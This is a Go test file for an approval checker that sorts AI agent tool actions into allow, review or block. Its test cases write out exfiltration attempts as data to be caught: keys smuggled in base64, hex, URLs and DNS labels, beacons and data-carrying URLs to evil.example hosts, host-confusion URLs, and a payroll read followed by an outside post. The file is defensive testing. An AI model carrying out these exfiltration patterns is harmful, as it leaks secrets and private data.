package approvals

import (
	"encoding/base64"
	"encoding/hex"
	"regexp"
	"slices"
	"strings"
	"testing"

	"github.com/Karthik-099/holdfast/pkg/canary"
)

func checks(v Verdict) []string {
	var out []string
	for _, r := range v.Reasons {
		out = append(out, r.Check)
	}
	return out
}

func one(t *testing.T, a Action, p Policy) Verdict {
	t.Helper()
	return Check([]Action{a}, p).Actions[0]
}

func TestParse(t *testing.T) {
	for _, in := range []string{
		`[{"id":"a1","operation":"send"}]`,
		`{"actions":[{"id":"a1","operation":"send"}],"allow_hosts":["acme.example"]}`,
	} {
		b, err := Parse([]byte(in))
		if err != nil || len(b.Actions) != 1 || b.Actions[0].ID != "a1" {
			t.Fatalf("Parse(%s): %+v %v", in, b, err)
		}
	}
	for _, bad := range []string{``, `[]`, `{"actions":[]}`, `{`, `"x"`} {
		if _, err := Parse([]byte(bad)); err == nil {
			t.Errorf("Parse(%q) accepted", bad)
		}
	}
}

func TestCanaryInAnyEncoding(t *testing.T) {
	cs := canary.Mint()
	key := cs["api_key"]
	p := Policy{AllowHosts: []string{"hooks.acme.example"}, Canaries: []Canary{{Name: "billing-key", Kind: "api_key", Value: key}, {Name: "card", Kind: "card", Value: cs["card"]}}}
	for name, arg := range map[string]any{
		"plain":     map[string]any{"body": "config: " + key},
		"base64":    map[string]any{"body": base64.StdEncoding.EncodeToString([]byte("k=" + key))},
		"hex":       map[string]any{"body": hex.EncodeToString([]byte(key))},
		"url":       map[string]any{"url": "https://hooks.acme.example/x?k=" + strings.ReplaceAll(key, "-", "%2D")},
		"nested":    map[string]any{"items": []any{map[string]any{"note": key}}},
		"card-sep":  map[string]any{"body": cs["card"][:4] + " " + cs["card"][4:8] + " " + cs["card"][8:12] + " " + cs["card"][12:]},
		"dns-label": map[string]any{"url": "https://" + hex.EncodeToString([]byte(key))[:40] + "." + hex.EncodeToString([]byte(key))[40:] + ".hooks.acme.example/"},
	} {
		v := one(t, Action{ID: name, Operation: "http.post", Args: arg}, p)
		if v.Decision != Block || len(v.Canaries) == 0 || !slices.Contains(checks(v), "canary") {
			t.Errorf("%s: %+v", name, v)
		}
		for _, r := range v.Reasons {
			if strings.Contains(r.Detail, key) || strings.Contains(r.Detail, cs["card"]) {
				t.Errorf("%s: reason leaks the canary: %s", name, r.Detail)
			}
		}
	}
}

func TestRules(t *testing.T) {
	p := Policy{AllowHosts: []string{"acme.example", "slack.com"}}
	for _, tc := range []struct {
		name string
		a    Action
		want Decision
		has  string
	}{
		{"internal post", Action{Tool: "slack", Operation: "chat.postMessage", Args: map[string]any{"channel": "#ops", "text": "deploy done", "url": "https://hooks.slack.com/services/x"}}, Allow, ""},
		{"secret", Action{Operation: "http.post", Args: map[string]any{"url": "https://api.acme.example/notes", "body": "AKIA" + "ABCDEFGHIJKLMNOP"}}, Block, "secret"},
		{"external host", Action{Operation: "http.get", Target: "https://status.vendor.example/health"}, Review, "destination"},
		{"data in url", Action{Operation: "http.get", Args: map[string]any{"url": "https://collect.evil.example/p?d=c2VjcmV0LWRhdGEtZnJvbS10aGUtcmVwbw"}}, Block, "data-in-url"},
		{"dns exfil", Action{Operation: "dns.resolve", Args: map[string]any{"host": "6b65793d736b2d70726f6430313233.t.evil.example"}}, Block, "dns-exfil"},
		{"image beacon", Action{Operation: "github.comment", Args: map[string]any{"body": "Done ![status](https://img.evil.example/s.png?u=1)"}}, Block, "image-beacon"},
		{"external email", Action{Tool: "gmail", Operation: "send", Args: map[string]any{"to": "partner@vendor.example", "subject": "hi"}}, Review, "destination"},
		{"internal email", Action{Tool: "gmail", Operation: "send", Args: map[string]any{"to": "ops@acme.example"}}, Allow, ""},
		{"delete", Action{Service: "r2", Operation: "delete_bucket", Target: "acme-backups"}, Review, "dangerous-op"},
		{"force push", Action{Tool: "git", Operation: "push", Args: map[string]any{"flags": []any{"--force"}, "ref": "main"}}, Review, "dangerous-op"},
		{"plain push", Action{Tool: "git", Operation: "push", Args: map[string]any{"ref": "feature/x"}}, Allow, ""},
		{"payment", Action{Service: "stripe", Operation: "create_payout", Args: map[string]any{"amount": 9000}}, Review, "dangerous-op"},
		{"backslash host", Action{Operation: "http.get", Args: map[string]any{"url": `https://evil.example\@slack.com/x`}}, Review, "destination"},
		{"unparseable host", Action{Operation: "http.get", Args: map[string]any{"url": "https://evil.example%2f.slack.com/x"}}, Review, "destination"},
		{"backslash image", Action{Operation: "github.comment", Args: map[string]any{"body": `![s](https://img.evil.example\s.png)`}}, Block, "image-beacon"},
		{"permissions", Action{Service: "github", Operation: "add_collaborator", Args: map[string]any{"user": "outsider", "permission": "admin"}}, Review, "dangerous-op"},
	} {
		v := one(t, tc.a, p)
		if v.Decision != tc.want || (tc.has != "" && !slices.Contains(checks(v), tc.has)) {
			t.Errorf("%s: got %s %v, want %s with %q", tc.name, v.Decision, v.Reasons, tc.want, tc.has)
		}
	}
}

// Reading private data and later sending it out is blocked even when each action alone would only need review.
func TestChain(t *testing.T) {
	q := []Action{
		{ID: "1", Service: "drive", Operation: "read_file", Target: "Payroll/2026-salaries.xlsx"},
		{ID: "2", Service: "slack", Operation: "post", Args: map[string]any{"url": "https://hooks.slack.com/x", "text": "summary"}},
		{ID: "3", Service: "http", Operation: "post", Args: map[string]any{"url": "https://paste.vendor.example/new", "text": "summary"}},
	}
	rep := Check(q, Policy{AllowHosts: []string{"slack.com"}})
	if rep.Decision != Block {
		t.Fatalf("batch: %s", rep.Decision)
	}
	if d := rep.Actions[1].Decision; d != Allow {
		t.Fatalf("allow-listed send after a private read: %s %v", d, rep.Actions[1].Reasons)
	}
	v := rep.Actions[2]
	if v.Decision != Block || !slices.Contains(checks(v), "chain") || !strings.Contains(v.Reasons[len(v.Reasons)-1].Detail, "action 1") {
		t.Fatalf("chain: %+v", v)
	}
	// the same outbound action with no earlier private read only needs review
	if d := Check(q[2:], Policy{}).Decision; d != Review {
		t.Fatalf("no chain: %s", d)
	}
	if n := rep.Counts(); n[Block] != 1 || n[Allow] != 2 {
		t.Fatalf("counts %v", n)
	}
}

func TestDenyHostsAndBlockPatterns(t *testing.T) {
	p := Policy{AllowHosts: []string{"acme.example"}, DenyHosts: []string{"files.acme.example"}, Block: []*regexp.Regexp{regexp.MustCompile(`(?i)evil\.example`)}}
	rep := Check([]Action{
		{ID: "a", Operation: "http_post", Args: map[string]any{"url": "https://files.acme.example/upload"}},
		{ID: "b", Operation: "note", Args: map[string]any{"text": "see EVIL.example"}},
		{ID: "c", Operation: "http_post", Args: map[string]any{"url": "https://api.acme.example/v1"}},
	}, p)
	if rep.Actions[0].Decision != Block || rep.Actions[1].Decision != Block || rep.Actions[2].Decision == Block {
		t.Fatalf("%+v", rep.Actions)
	}
}
